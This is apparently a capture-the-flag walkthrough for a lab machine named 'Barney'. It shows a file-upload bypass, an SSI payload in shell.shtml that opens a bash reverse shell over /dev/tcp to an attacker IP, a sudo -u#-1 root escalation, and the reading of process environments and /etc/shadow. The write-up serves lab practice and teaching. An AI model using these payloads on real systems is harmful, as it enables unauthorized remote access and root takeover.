## Barney (ecored)


### Enumeration 
	80 http (upload form)

**note hint**
	
Barney may seem unsofisticated but always seem to come back as quite smart on rare occasions... Provide a steady supply of beer and you may get something more than a BURRRRRRPPPP!

## Initial access

**In Burpp**

```bash
POST / HTTP/1.1
Host: 10.0.1.1
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary3eoKp0wAsowZgBc2
Content-Length: 142

------WebKitFormBoundary3eoKp0wAsowZgBc2
Content-Disposition: form-data; name="file_upload"


------WebKitFormBoundary3eoKp0wAsowZgBc2--
```

**note**:

 as the hint suggest , swap 
	
	**file_upload == beer**
	 
one other thing is to vary .php extensions (phar is allowed but not executed)

### exploitation 

```bash
POST / HTTP/1.1
Host: 10.0.1.1
Content-Length: 254
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryQaJljcZuHcdSkFkW
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: http://10.0.1.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.0.1.1/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryQaJljcZuHcdSkFkW
Content-Disposition: form-data; name="beer"; filename="shell.shtml"
Content-Type: text/html

<!--#exec cmd='bash -c "bash -i >& /dev/tcp/10.10.X.X/9001 0>&1"' -->

------WebKitFormBoundaryQaJljcZuHcdSkFkW--
```
**revshell granted**

### privesc 
```code
www-data@barney:/var/www/html$ ls
ETSCTF.html  index.php	shell.phar  shell.shtml
www-data@barney:/var/www/html$ sudo -l 
User www-data may run the following commands on barney:
    (ALL, !root) NOPASSWD: ALL
```
	
**payload ::  sudo --version (Sudo version 1.8.27)**


```bash
root way :www-data@barney:/var/www/html$ sudo -u#-1 whoami (response : root)
```
## flags
[other] 
	
	beer swapping source code /* index.php 2 flags 
	ETSCTF.html

[env]

	env  $(cat /proc/*/environ|tr '\0' '\n'|grep -i ETSCTF)

[system]

	/etc/passwd
	/etc/shadow

[root]
	
	/root/ETSCTF


